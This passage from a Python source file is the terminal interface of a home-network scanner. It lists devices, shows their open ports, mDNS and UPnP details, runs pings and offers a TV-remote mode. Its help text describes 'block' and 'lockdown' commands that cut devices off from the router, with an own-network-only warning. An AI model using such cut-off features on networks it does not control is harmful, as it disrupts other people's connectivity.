        avail = w - len(prompt) - 2
        shown = self.input[-avail:] if len(self.input) > avail else self.input
        self.put(h - 1, 0, prompt, self.color("cmd"))
        self.put(h - 1, len(prompt), shown)
        if not self.input:
            self.put(h - 1, len(prompt), self.placeholder(), self.color("dim"))
        try:
            curses.curs_set(1)
            self.scr.move(h - 1, min(w - 2, len(prompt) + len(shown)))
        except curses.error:
            pass
        self.scr.refresh()

    def draw_hint(self, y, parts):
        """parts: list of (text, kind) where kind is 'cmd', 'dim' or 'info'."""
        x = 1
        _, w = self.scr.getmaxyx()
        for text, kind in parts:
            if x >= w - 1:
                break
            text = asciify(text)
            self.put(y, x, text, self.color(kind))
            x += len(text)

    def placeholder(self):
        if self.view == "session" and self.session:
            return self.session.prompt
        if self.view == "list" and self.devices:
            return "type a command (Tab completes) — or ↑↓ + Enter for device info"
        if self.view in ("info", "ping"):
            return "type a command — Esc to go back"
        return "type a command (try: help)"

    def hints(self):
        """Context-aware command suggestions for the two hint lines."""
        sep = ("  ·  ", "dim")
        def cmds(items):
            out = []
            for i, it in enumerate(items):
                if i:
                    out.append(sep)
                out.append((it, "cmd"))
            return out

        if self.input.strip():
            buf = self.input
            word = buf.split()[0].lower() if buf.split() else ""
            cmd = ALIASES.get(word, word)
            line1 = []
            if cmd in COMMANDS and re.search(r"\s", buf):
                usage, desc = COMMANDS[cmd]
                line1 = [(usage, "cmd"), (f"  — {desc}", "dim")]
            else:
                _, _, m, _ = self.completions(buf)
                line1 = [("commands: ", "dim")] + cmds(m or list(COMMANDS))
            _, partial, matches, style = self.completions(buf)
            line2 = []
            if matches and style != "cmd":
                line2 = [("Tab → ", "dim"), (", ".join(matches[:10]) + (" …" if len(matches) > 10 else ""), "info")]
            elif style == "cmd" and len(matches) == 1:
                line2 = [("Tab → ", "dim"), (matches[0], "info"), (f"  {COMMANDS[matches[0]][1]}", "dim")]
            else:
                line2 = [("Enter to run  ·  Esc to clear  ·  Ctrl-P previous command", "dim")]
            return line1, line2

        d = self.current_device()
        r = self.ref(d) if d else "<device>"
        if self.view == "help":
            return [("Esc / Enter back to the device list", "dim")], []
        if self.view == "session" and self.session:
            sess = self.session
            line1 = [(f"{sess.name}: ", "dim")] + cmds(sess.hints() or ["type and press Enter"])
            line2 = [("Esc close  |  ", "dim")]
            line2 += [(":command runs an app command (e.g. :info " + r + ")", "dim")] if sess.mode == "keys" else \
                     [("/command runs an app command  |  Up/Dn scroll the log", "dim")]
            return line1, line2
        if self.view == "ping":
            return ([("Esc stop & go back", "dim"), sep] + cmds([f"info {r}", f'label {r} "name"']),
                    [("Tip: turn the device off/on or walk it around — watch replies stop/start", "dim")])
        if self.view == "info":
            inf = self.info.get(self.info_ip, {})
            nxt = []
            if inf.get("ports") and any(p in REMOTE_PORTS for p in inf["ports"]):
                nxt.append(f"remote {r}")
            if not (d.get("is_self") or d.get("is_router")):
                nxt.append(f"block {r}")
            nxt += [f'label {r} "{self.suggest_label(d, inf)}"', f"ping {r}"]
            if any(p in WEB_PORTS for p in inf.get("ports") or []):
                nxt.append(f"open {r}")
            nxt += [f"copy {r} mac", f"info {r}"]
            return ([("Next: ", "dim")] + cmds(nxt),
                    [("Esc back  ·  ↑↓ scroll  ·  ", "dim")] + cmds(["info <Tab>"]) + [(" another device", "dim")])
        if not self.devices:
            return ([("Scanning your network… ", "dim")] + cmds(["help", "quit"]), [])
        line1 = [("Next: ", "dim")] + cmds([f"info {r}", f'label {r} "name"', f"ping {r}", f"copy {r}"])
        line2 = cmds(["scan", "filter <text>", "sort name", "watch", "export", "help"]) + \
            [("   ↑↓ select · Enter info · Tab complete", "dim")]
        return line1, line2

    def suggest_label(self, d, inf):
        if not d:
            return "name"
        g = inf.get("guess")
        if g and g[0] not in ("Unknown",) and not g[0].startswith("Phone, tablet"):
            return g[0].split(" (")[0].split(" — ")[0]
        return "name"

    def draw_list(self, top, height, w):
        devs = self.visible()
        if not devs and not self.devices and self._layout["mode"] == "plain":
            art = next((a for a in ((LOGO, LOGO_SMALL) if UNICODE_OK else (LOGO_SMALL,))
                        if w >= max(map(len, a)) + 2 and height >= len(a) + 3), None)
            if art:
                y = top + max(0, (height - len(art) - 2) // 2)
                self.draw_logo(y, max(0, (w - max(map(len, art))) // 2), art)
                self.put(y + len(art) + 1, max(0, (w - 24) // 2), "Scanning your network...", self.color("dim"))
                return
        if not devs:
            msg = ("Scanning… devices will appear here in a few seconds." if self.scanning or not self.devices
                   else f"No devices match the filter '{self.filter}'. Press Esc to clear it.")
            self.put(top + 1, 2, msg, self.color("dim"))
            return
        fixed = 4 + 16 + 18
        flex = max(30, w - fixed - 2)
        wn, wv = int(flex * 0.36), int(flex * 0.32)
        wt = flex - wn - wv
        cols = [("#", 4), ("IP ADDRESS", 16), ("MAC ADDRESS", 18), ("NAME", wn), ("VENDOR", wv), ("TYPE / NOTES", wt)]

        def fmt(vals):
            out = ""
            for (_, width), v in zip(cols, vals):
                v = asciify(v)
                v = v if len(v) < width else v[: width - 2] + "…"
                out += v.ljust(width)
            return out

        self.put(top, 0, fmt([c for c, _ in cols]).ljust(w), self.color("head"))
        rows = height - 1
        self.sel = max(0, min(self.sel, len(devs) - 1))
        if self.sel < self.top:
            self.top = self.sel
        if self.sel >= self.top + rows:
            self.top = self.sel - rows + 1
        self.top = max(0, min(self.top, max(0, len(devs) - rows)))
        for i, d in enumerate(devs[self.top:self.top + rows]):
            idx = self.top + i
            name = display_name(d) or "-"
            if d.get("label") and d.get("hostname") and d["hostname"] != d["label"]:
                name = f"{d['label']} ({d['hostname']})"
            notes = [self.type_of(d)] if self.type_of(d) else []
            notes += d.get("notes", [])
            vals = [str(idx + 1), d["ip"], d["mac"], name, d.get("vendor") or "-", ", ".join(n for n in notes if n)]
            attr = 0
            if d.get("is_router"):
                attr = self.color("good")
            elif d.get("is_self"):
                attr = self.color("self")
            if d.get("label"):
                attr |= curses.A_BOLD
            if idx == self.sel:
                attr = curses.A_REVERSE | (attr & curses.A_BOLD)
            self.put(top + 1 + i, 0, fmt(vals).ljust(w), attr)
        if len(devs) > rows:
            self.put(top + height - 1, w - 22, f" {self.top + 1}-{min(len(devs), self.top + rows)} of {len(devs)} ",
                     self.color("dim"))

    def info_lines(self):
        d = self.current_device()
        inf = self.info.get(self.info_ip, {})
        pend = inf.get("pending", set())
        spin = "|/-\\"[int(time.time() * 8) % 4]
        L = []
        add = lambda text="", kind="info": L.append((text, kind))
        if not d:
            add("That device is no longer in the list (it may have left the network).", "warn")
            return L
        title = display_name(d) or d["ip"]
        add(title + (f"   (hostname: {d['hostname']})" if d.get("label") and d.get("hostname") else ""), "title")
        g = inf.get("guess")
        if g:
            add(f"  Looks like: {g[0]}" + (f"   — {g[1]}" if g[1] else "") + (f"   {spin}" if pend else ""), "good")
        if inf.get("stale") and not pend:
            add("  (device answered slowly this time - some sections show results from your earlier 'info')", "warn")
        add()
        add("IDENTITY", "head")
        add(f"  IP address    {d['ip']}")
        rnd = "randomized" in (d.get("vendor") or "")
        add(f"  MAC address   {d['mac']}" + ("   (private/randomized: the device made this up, so the maker is hidden)"
                                             if rnd else ""))
        add(f"  Vendor        {d.get('vendor') or 'unknown'}")
        names = dict(d.get("names") or {})
        if inf.get("netbios"):
            names["netbios"] = inf["netbios"]
        nm = "   ".join(f"{k}: {v}" for k, v in (("Bonjour", names.get("mdns")), ("NetBIOS", names.get("netbios")),
                                                    ("DNS", names.get("dns"))) if v)
        add(f"  Names         {nm or 'none advertised'}")
        if d.get("label"):
            add(f"  Your label    {d['label']}")
        roles = [n for n in d.get("notes", []) if n != "no ping"]
        if roles:
            add(f"  Role          {', '.join(roles)}")
        add()
        add("REACHABILITY", "head")
        add(f"  Ping          {inf.get('ping') or (spin + ' pinging…' if 'ping' in pend else 'n/a')}")
        add()
        add("OPEN PORTS", "head")
        if "ports" in pend:
            add(f"  {spin} checking {len(PORTS)} common ports…", "dim")
        elif inf.get("ports"):
            for p in inf["ports"]:
                add(f"  {str(p).ljust(6)}  {PORTS.get(p, '')}")
        else:
            add("  none of the common ports are open (typical for phones and locked-down devices)", "dim")
        if "web" in pend:
            add(f"  {spin} reading web pages…", "dim")
        for wpage in inf.get("web") or []:
            extra = "  ".join(x for x in (f'"{wpage["title"]}"' if wpage["title"] else "",
                                          f"server: {wpage['server']}" if wpage["server"] else "",
                                          f"HTTP {wpage['status']}") if x)
            add(f"  web: {wpage['url']}  {extra}", "good")
        add()
        add("BONJOUR / mDNS SERVICES", "head")
        mdns = inf.get("mdns")
        if "mdns" in pend:
            add(f"  {spin} asking the device what it advertises…", "dim")
        elif mdns and (mdns["services"] or mdns["props"]):
            for stype, label in mdns["services"]:
                add(f"  {stype.ljust(28)} {label}")
            for k, v in mdns["props"].items():
                pretty = {"fn": "friendly name", "md": "model", "am": "model", "rpMd": "model",
                          "ty": "printer", "usb_MDL": "model", "usb_MFG": "maker"}.get(k, k)
                add(f"  {pretty.ljust(14)} {v}", "good")
        else:
            add("  nothing advertised", "dim")
        add()
        add("UPnP / DLNA (smart TVs, consoles, media servers, routers)", "head")
        up = inf.get("upnp")
        if "upnp" in pend:
            add(f"  {spin} sending UPnP discovery…", "dim")
        elif up:
            for k in ("friendlyName", "manufacturer", "modelName", "modelNumber", "modelDescription",
                      "deviceType", "server"):
                if up.get(k):
                    add(f"  {k.ljust(17)} {up[k]}", "good" if k in ("friendlyName", "modelName") else "info")
        else:
            add("  no UPnP response", "dim")
        for e in inf.get("errors", []):
            add(f"  error: {e}", "error")
        if not pend:
            add()
            add("Done. See the Next: line below for follow-up commands.", "dim")
        return L

    def draw_info(self, top, height, w):
        lines = self.info_lines()
        self.scroll = max(0, min(self.scroll, max(0, len(lines) - height)))
        for i, (text, kind) in enumerate(lines[self.scroll:self.scroll + height]):
            self.put(top + i, 1, text, self.color(kind))
        if len(lines) > height:
            self.put(top + height - 1, w - 16, " ↑↓ more ", self.color("dim"))

    def draw_session(self, top, height, w):
        sess = self.session
        if not sess:
            self.view = "list"
            return
        self.put(top, 1, sess.title, self.color("title"))
        y = top + 1
        for text, kind in sess.panel():
            if y >= top + height:
                return
            self.put(y, 1, text, self.color(kind))
            y += 1
        avail = top + height - y
        lines = sess.lines
        self.scroll = min(self.scroll, max(0, len(lines) - avail))
        end = len(lines) - self.scroll
        for i, (text, kind) in enumerate(lines[max(0, end - avail):end]):
            self.put(y + i, 1, text, self.color(kind))
        if self.scroll:
            self.put(top + height - 1, w - 22, f" scrolled back {self.scroll} ", self.color("dim"))

    def draw_ping(self, top, height, w):
        self.put(top, 1, self.ping_stats(), self.color("good"))
        lines = self.ping_lines[-(height - 2):]
        for i, l in enumerate(lines):
            kind = "warn" if "timeout" in l.lower() or "unreachable" in l.lower() else "info"
            self.put(top + 2 + i, 1, l, self.color(kind))

    def draw_help(self, top, height, w):
        L = [("COMMANDS  (<device> can be a label, hostname, IP, MAC, or row number like #3)", "head")]
        for c, (usage, desc) in COMMANDS.items():
            L.append((f"  {usage.ljust(30)} {desc}", "info"))
        L += [("", "info"), ("KEYS", "head"),
              ("  Tab                autocomplete commands and device names (press again to cycle)", "info"),
              ("  ↑ ↓ PgUp PgDn      move through the list / scroll details", "info"),
              ("  Enter              (empty prompt) show info for the highlighted device", "info"),
              ("  Esc                clear the prompt / go back / clear the filter", "info"),
              ("  Ctrl-P / Ctrl-N    previous / next command from history", "info"),
              ("  Ctrl-U / Ctrl-W    clear the line / delete a word", "info"),
              ("", "info"), ("TV REMOTE", "head"),
              ("  remote <device> turns an Android/Google TV or Roku into a remote you drive with the", "info"),
              ("  keyboard (arrows, Enter, volume, etc.). Esc closes it. Android TV asks you to pair", "info"),
              ("  once - the TV shows a code, you type it, and it remembers netfuk after that.", "info"),
              ("", "info"), ("TIPS", "head"),
              ("  • To find out which row is which device: run 'watch', switch that device's Wi-Fi off,", "info"),
              ("    and see which one leaves — or 'ping' it and watch replies stop.", "info"),
              ("  • Phones use private (randomized) MACs per network; a label sticks unless the phone", "info"),
              ("    rotates its address. You can turn this off per-network in the phone's Wi-Fi settings.", "info"),
              ("  • Sleeping phones may not appear — wake them and rescan.", "info"),
              ("  • 'block <device>' (needs sudo) cuts it off from the router; Esc or", "info"),
              ("    'unblock' reconnects it in seconds. Own networks and devices only!", "info"),
              ("  • 'lockdown' (needs sudo) cuts off every device except this computer and the", "info"),
              ("    router at once; Esc or 'release' reconnects them all. Own network only!", "info")]
        self.scroll = max(0, min(self.scroll, max(0, len(L) - height)))
        for i, (text, kind) in enumerate(L[self.scroll:self.scroll + height]):
            self.put(top + i, 1, text, self.color(kind))

    # ---------------- main loop ----------------

    def run(self):
        curses.start_color()
        try:
            curses.use_default_colors()
            bg = -1
        except curses.error:
            bg = curses.COLOR_BLACK
        curses.init_pair(1, curses.COLOR_CYAN, bg)
        curses.init_pair(2, curses.COLOR_BLACK, curses.COLOR_CYAN)
        curses.init_pair(3, curses.COLOR_YELLOW, bg)
        curses.init_pair(4, curses.COLOR_GREEN, bg)
        curses.init_pair(5, curses.COLOR_BLUE, bg)
        curses.init_pair(6, curses.COLOR_RED, bg)
        curses.init_pair(7, curses.COLOR_MAGENTA, bg)
        # Logo: your terminal's default text colour (pink in your profile). If default
        # colours aren't supported, fall back to the closest 256-colour pink.
        curses.init_pair(8, -1 if bg == -1 else (204 if curses.COLORS >= 256 else curses.COLOR_MAGENTA), bg)
        self.scr.keypad(True)
        self.scr.idlok(False)      # no hardware scrolling tricks: redraw lines in place
        self.scr.timeout(120)
        self.start_scan()
        while self.running:
            self.draw()
            try:
                k = self.scr.get_wch()
            except curses.error:
                continue
            if k == curses.KEY_RESIZE:
                continue
            self.handle_key(k)
        self.stop_ping()
        self.close_session()
        self.watching = False


UNICODE_OK = False


def main():
    global UNICODE_OK
    os.environ.setdefault("ESCDELAY", "25")
    # Needed for curses to measure UTF-8 block characters correctly.
    locale.setlocale(locale.LC_ALL, "")
    UNICODE_OK = "UTF-8" in (locale.nl_langinfo(locale.CODESET) or "").upper()
    try:
        curses.wrapper(lambda scr: App(scr).run())
    except KeyboardInterrupt:
        pass

if __name__ == "__main__":
    if "--cli" in sys.argv:
        sys.argv.remove("--cli")
        cli_main()
    else:
        try:
            main()
        except KeyboardInterrupt:
            sys.exit(130)
